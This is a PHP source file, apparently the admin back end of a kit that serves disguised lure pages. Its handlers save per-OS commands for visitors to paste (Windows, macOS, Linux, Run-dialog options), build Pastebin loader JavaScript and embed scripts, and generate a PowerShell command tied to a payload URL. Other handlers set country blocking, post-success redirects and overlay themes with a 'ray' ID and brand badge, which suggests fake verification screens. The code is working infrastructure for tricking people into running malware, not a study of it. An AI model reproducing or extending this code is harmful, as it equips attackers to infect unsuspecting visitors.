<?php
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
if (isset($_POST['action']) && $_POST['action'] === 'set_pastebin') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token) {
        echo json_encode(['error' => 'no token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }

    $urlRaw = normalize_pastebin_raw_url((string)($_POST['pastebin_url_raw'] ?? ''));
    $loaderRaw = normalize_pastebin_raw_url((string)($_POST['pastebin_loader_raw'] ?? ''));

    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $pdo2->prepare("UPDATE files SET pastebin_url_raw = ?, pastebin_loader_raw = ? WHERE token = ?")
        ->execute([$urlRaw, $loaderRaw, $token]);
    dash_audit($pdo, $dashUser, 'pastebin_set', $token);

    $pathStmt = $pdo2->prepare("SELECT stream_path FROM files WHERE token = ? LIMIT 1");
    $pathStmt->execute([$token]);
    $sp = sanitize_stream_path((string)($pathStmt->fetchColumn() ?: ''));

    echo json_encode([
        'ok'                  => 1,
        'pastebin_url_raw'    => $urlRaw,
        'pastebin_loader_raw' => $loaderRaw,
        'loader_js'           => build_pastebin_loader_js($urlRaw),
        'paste1_js'           => build_pastebin_paste1_js(stream_api_public_url($sp, $token)),
        'url_txt_loader_js'   => build_url_txt_loader_js($sp),
        'embed_src'           => embed_script_src($sp, $token, $loaderRaw, $urlRaw),
        'api_url'             => stream_api_public_url($sp, $token),
    ], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'template_assign') {
    header('Content-Type: application/json; charset=utf-8');
    $token  = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    $tplRaw = $_POST['template_id'] ?? '';
    $tpl_id = ($tplRaw === '' || $tplRaw === null) ? null : (int)$tplRaw;

    $tplWinRaw = $_POST['template_id_windows'] ?? '';
    $tpl_win = ($tplWinRaw === '' || $tplWinRaw === null) ? null : (int)$tplWinRaw;
    $tplMacRaw = $_POST['template_id_macos'] ?? '';
    $tpl_mac = ($tplMacRaw === '' || $tplMacRaw === null) ? null : (int)$tplMacRaw;
    $tplLinRaw = $_POST['template_id_linux'] ?? '';
    $tpl_lin = ($tplLinRaw === '' || $tplLinRaw === null) ? null : (int)$tplLinRaw;

    if (!$token) {
        echo json_encode(['error' => 'no token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }

    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    $pdo2->exec('PRAGMA busy_timeout=30000');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }

    $fStmt = $pdo2->prepare("SELECT token FROM files WHERE token = ? LIMIT 1");
    $fStmt->execute([$token]);
    if (!$fStmt->fetchColumn()) {
        echo json_encode(['error' => 'file not found']);
        exit;
    }

    foreach ([$tpl_id, $tpl_win, $tpl_mac, $tpl_lin] as $checkId) {
        if ($checkId !== null && !dash_can_use_template($pdo2, $dashUser, $checkId)) {
            echo json_encode(['error' => 'template not found']);
            exit;
        }
    }

    $pdo2->prepare("UPDATE files SET template_id = ?, template_id_windows = ?, template_id_macos = ?, template_id_linux = ? WHERE token = ?")
        ->execute([$tpl_id, $tpl_win, $tpl_mac, $tpl_lin, $token]);
    dash_audit($pdo, $dashUser, 'template_assign', $token . ' → ' . ($tpl_id ?? 'default') . ' win=' . ($tpl_win ?? '-') . ' mac=' . ($tpl_mac ?? '-') . ' lin=' . ($tpl_lin ?? '-'));
    echo json_encode([
        'ok' => 1,
        'template_id' => $tpl_id,
        'template_id_windows' => $tpl_win,
        'template_id_macos' => $tpl_mac,
        'template_id_linux' => $tpl_lin,
    ]);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'template_preview') {
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('X-Robots-Tag: noindex');

    $tplRaw = $_GET['template_id'] ?? '';
    $tpl_id = ($tplRaw === '' || $tplRaw === null) ? null : (int)$tplRaw;
    if ($tpl_id !== null && $tpl_id > 0) {
        if (!dash_can_use_template($pdo, $dashUser, $tpl_id)) {
            http_response_code(403);
            echo '<!DOCTYPE html><html><body style="font:13px system-ui;padding:16px;color:#a44">Forbidden</body></html>';
            exit;
        }
    } else {
        $tpl_id = null;
    }

    $theme = template_theme_defaults();
    if (isset($_GET['blur'])) {
        $theme['blur'] = max(0, min(40, (int)$_GET['blur']));
    }
    if (isset($_GET['overlay'])) {
        $theme['overlay'] = max(0, min(0.95, round((float)$_GET['overlay'], 2)));
    }
    if (isset($_GET['accent']) && preg_match('/^#[0-9A-Fa-f]{6}$/', (string)$_GET['accent'])) {
        $theme['accent'] = strtolower((string)$_GET['accent']);
    }
    if (isset($_GET['radius'])) {
        $theme['radius'] = max(0, min(28, (int)$_GET['radius']));
    }
    if (isset($_GET['shadow'])) {
        $theme['shadow'] = max(0, min(40, (int)$_GET['shadow']));
    }
    if (isset($_GET['show_ray'])) {
        $theme['show_ray'] = !empty($_GET['show_ray']) ? 1 : 0;
    }
    if (isset($_GET['show_brand'])) {
        $theme['show_brand'] = !empty($_GET['show_brand']) ? 1 : 0;
    }
    if (isset($_GET['note'])) {
        $theme['note'] = sanitize_theme_note((string)$_GET['note']);
    }
    $theme['show_note'] = $theme['note'] !== '' ? 1 : 0;

    $commands = [
        'windows' => (string)($_GET['cmd_win'] ?? ''),
        'macos'   => (string)($_GET['cmd_mac'] ?? ''),
        'linux'   => (string)($_GET['cmd_linux'] ?? ''),
        'winr'    => !empty($_GET['winr']),
        'wine'    => !empty($_GET['wine']),
    ];

    $js = build_template_js_for_preview($pdo, $tpl_id, $theme, $commands);
    echo render_template_preview_html($js);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'template_theme_save') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token) {
        echo json_encode(['error' => 'no token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    $theme = template_theme_defaults();
    if (isset($_POST['blur'])) {
        $theme['blur'] = max(0, min(40, (int)$_POST['blur']));
    }
    if (isset($_POST['overlay'])) {
        $theme['overlay'] = max(0, min(0.95, round((float)$_POST['overlay'], 2)));
    }
    if (isset($_POST['accent']) && preg_match('/^#[0-9A-Fa-f]{6}$/', (string)$_POST['accent'])) {
        $theme['accent'] = strtolower((string)$_POST['accent']);
    }
    if (isset($_POST['radius'])) {
        $theme['radius'] = max(0, min(28, (int)$_POST['radius']));
    }
    if (isset($_POST['shadow'])) {
        $theme['shadow'] = max(0, min(40, (int)$_POST['shadow']));
    }
    if (isset($_POST['show_ray'])) {
        $theme['show_ray'] = !empty($_POST['show_ray']) ? 1 : 0;
    }
    if (isset($_POST['show_brand'])) {
        $theme['show_brand'] = !empty($_POST['show_brand']) ? 1 : 0;
    }
    if (isset($_POST['note'])) {
        $theme['note'] = sanitize_theme_note((string)$_POST['note']);
    }
    $theme = parse_template_theme(json_encode($theme));
    $encoded = encode_template_theme($theme);
    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $pdo2->prepare("UPDATE files SET template_theme = ? WHERE token = ?")->execute([$encoded, $token]);
    dash_audit($pdo2, $dashUser, 'template_theme_save', $token);
    echo json_encode(['ok' => 1, 'theme' => $theme], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'platform_commands_save') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if ($token === '') {
        echo json_encode(['ok' => 0, 'error' => 'token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $cmds = parse_platform_commands(json_encode([
        'windows' => (string)($_POST['cmd_windows'] ?? ''),
        'macos'   => (string)($_POST['cmd_macos'] ?? ''),
        'linux'   => (string)($_POST['cmd_linux'] ?? ''),
    ]));
    $encoded = encode_platform_commands($cmds);
    $pdo2->prepare("UPDATE files SET platform_commands = ? WHERE token = ?")->execute([$encoded, $token]);
    dash_audit($pdo2, $dashUser, 'platform_commands_save', $token);
    echo json_encode(['ok' => 1, 'platform_commands' => $cmds], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'blocked_countries_save') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if ($token === '') {
        echo json_encode(['ok' => 0, 'error' => 'token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    $pdo2 = open_stats_pdo();
    $codes = parse_blocked_countries((string)($_POST['codes'] ?? ''));
    $saved = encode_blocked_countries($codes);
    $pdo2->prepare("UPDATE files SET blocked_countries = ? WHERE token = ?")
        ->execute([$saved, $token]);
    dash_audit($pdo2, $dashUser, 'blocked_countries_save', $token);
    echo json_encode(['ok' => 1, 'blocked_countries' => json_decode($saved, true) ?: []], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'success_redirect_save') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token) {
        echo json_encode(['error' => 'no token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    $raw = (string)($_POST['url'] ?? '');
    $url = sanitize_success_redirect_url($raw);
    if ($raw !== '' && $url === '') {
        echo json_encode(['error' => 'invalid url']);
        exit;
    }
    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    $pdo2->exec('PRAGMA busy_timeout=30000');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $pdo2->prepare("UPDATE files SET success_redirect_url = ? WHERE token = ?")->execute([$url, $token]);
    dash_audit($pdo2, $dashUser, 'success_redirect_save', $token . ($url !== '' ? ' → ' . $url : ' cleared'));
    echo json_encode(['ok' => 1, 'success_redirect_url' => $url], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'static_ps_reload') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if ($token === '') {
        echo json_encode(['ok' => 0, 'error' => 'token']);
        exit;
    }
    if (!dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    require_once CFMD_APP . '/engine.php';
    $pdo2 = open_stats_pdo();
    $proto = request_scheme() . '://';
    $hostName = stream_command_host($pdo2, $token, (string)($_SERVER['HTTP_HOST'] ?? 'localhost'));
    $serverUrl = build_payload_url($proto, $hostName);
    $force = !isset($_POST['ensure_only']) || $_POST['ensure_only'] !== '1';
    $static = ensure_static_ps_command($pdo2, $token, $serverUrl, $force);
    dash_audit($pdo2, $dashUser, $force ? 'static_ps_reload' : 'static_ps_ensure', $token);
    echo json_encode([
        'ok' => 1,
        'static_ps_command' => $static['command'],
        'static_ps_key' => $static['key'],
    ], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'look_presets') {
    header('Content-Type: application/json; charset=utf-8');
    $mine = [];
    try {
        $mine = dash_get_look_presets($pdo, $dashUser);
        foreach ($mine as &$p) {
            $p['builtin'] = 0;
        }
        unset($p);
    } catch (Throwable $e) {
        $mine = [];
    }
    echo json_encode([
        'ok' => 1,
        'builtin' => builtin_look_presets(),
        'presets' => $mine,
    ], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'look_preset_save') {
    header('Content-Type: application/json; charset=utf-8');
    $name = trim((string)($_POST['name'] ?? ''));
    $editId = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)($_POST['id'] ?? ''));
    if ($editId !== '' && str_starts_with($editId, 'builtin_')) {
        echo json_encode(['error' => 'builtin']);
        exit;
    }
    if ($editId === '' && ($name === '' || strlen($name) > 60)) {
        echo json_encode(['error' => 'empty name']);
        exit;
    }
    if ($name !== '' && strlen($name) > 60) {
        echo json_encode(['error' => 'empty name']);
        exit;
    }
    $theme = parse_template_theme(json_encode([
        'blur' => $_POST['blur'] ?? 12,
        'overlay' => $_POST['overlay'] ?? 0.45,
        'accent' => $_POST['accent'] ?? '#4285f4',
    ]));
    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $list = dash_get_look_presets($pdo2, $dashUser);

    if ($editId !== '') {
        $found = false;
        foreach ($list as &$row) {
            if ((string)$row['id'] !== $editId) {
                continue;
            }
            $found = true;
            if ($name !== '') {
                $row['name'] = $name;
            }
            $row['blur'] = $theme['blur'];
            $row['overlay'] = $theme['overlay'];
            $row['accent'] = $theme['accent'];
            $saved = $row;
            break;
        }
        unset($row);
        if (!$found) {
            echo json_encode(['error' => 'not found']);
            exit;
        }
        dash_save_look_presets($pdo2, $dashUser, $list);
        dash_audit($pdo2, $dashUser, 'look_preset_update', $saved['name'] ?? $editId);
        echo json_encode(['ok' => 1, 'preset' => $saved + ['builtin' => 0], 'updated' => 1], JSON_UNESCAPED_UNICODE);
        exit;
    }

    if (count($list) >= 24) {
        echo json_encode(['error' => 'limit']);
        exit;
    }
    $id = bin2hex(random_bytes(6));
    $row = [
        'id' => $id,
        'name' => $name,
        'blur' => $theme['blur'],
        'overlay' => $theme['overlay'],
        'accent' => $theme['accent'],
    ];
    $list[] = $row;
    dash_save_look_presets($pdo2, $dashUser, $list);
    dash_audit($pdo2, $dashUser, 'look_preset_save', $name);
    echo json_encode(['ok' => 1, 'preset' => $row + ['builtin' => 0], 'updated' => 0], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'look_preset_delete') {
    header('Content-Type: application/json; charset=utf-8');
    $id = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)($_POST['id'] ?? ''));
    if ($id === '' || str_starts_with($id, 'builtin_')) {
        echo json_encode(['error' => 'bad id']);
        exit;
    }
    $pdo2 = open_stats_pdo();
    $pdo2->exec('PRAGMA journal_mode=WAL');
    try { init_stats_db($pdo2); } catch (Throwable $e) { cfmd_log('stats', 'init_stats_db failed', $e); }
    $list = array_values(array_filter(
        dash_get_look_presets($pdo2, $dashUser),
        static fn($p) => (string)$p['id'] !== $id
    ));
    dash_save_look_presets($pdo2, $dashUser, $list);
    dash_audit($pdo2, $dashUser, 'look_preset_delete', $id);
    echo json_encode(['ok' => 1, 'presets' => $list], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'template_get') {
    header('Content-Type: application/json; charset=utf-8');
    dash_require_admin($dashUser);
    $id = (int)($_GET['id'] ?? 0);
    if (!$id) { echo json_encode(['error'=>'no id']); exit; }
    $pdo2 = open_stats_pdo();
    $row = $pdo2->prepare("SELECT * FROM templates WHERE id=?");
    $row->execute([$id]);
    $t = $row->fetch(PDO::FETCH_ASSOC);
    echo json_encode($t ?: ['error'=>'not found'], JSON_UNESCAPED_UNICODE);
    exit;
}
